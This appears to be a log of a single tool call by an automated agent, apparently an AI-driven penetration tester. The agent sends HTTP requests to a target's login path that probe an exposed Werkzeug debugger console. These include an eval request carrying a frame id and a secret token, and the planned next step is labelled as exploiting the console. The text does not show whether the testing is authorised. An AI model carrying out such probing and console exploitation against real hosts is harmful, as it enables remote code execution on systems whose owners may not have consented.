# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 若 debug.js 正常返回说明调试台拦截生效需检查 eval 参数；若 405/404 说明工具改写了 query 或调试台仅对特定 URL 生效","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"concurrent":1,"delay-seconds":0,"https":"auto","max-body-size":2048,"method":"GET","paths":"/login?__debugger__=yes\u0026cmd=resource\u0026f=debugger.js\n/login?__debugger__=yes\u0026cmd=eval\u0026frm=140194247264064\u0026s=H51dIIzgA8ugGHJjRuLX","redirect-times":0,"timeout":10},"identifier":"debugger_resource_probe","next_movements":[{"id":"werkzeug_console_exploit","op":"doing"},{"id":"debugger_eval_fix","op":"doing"}]}
```

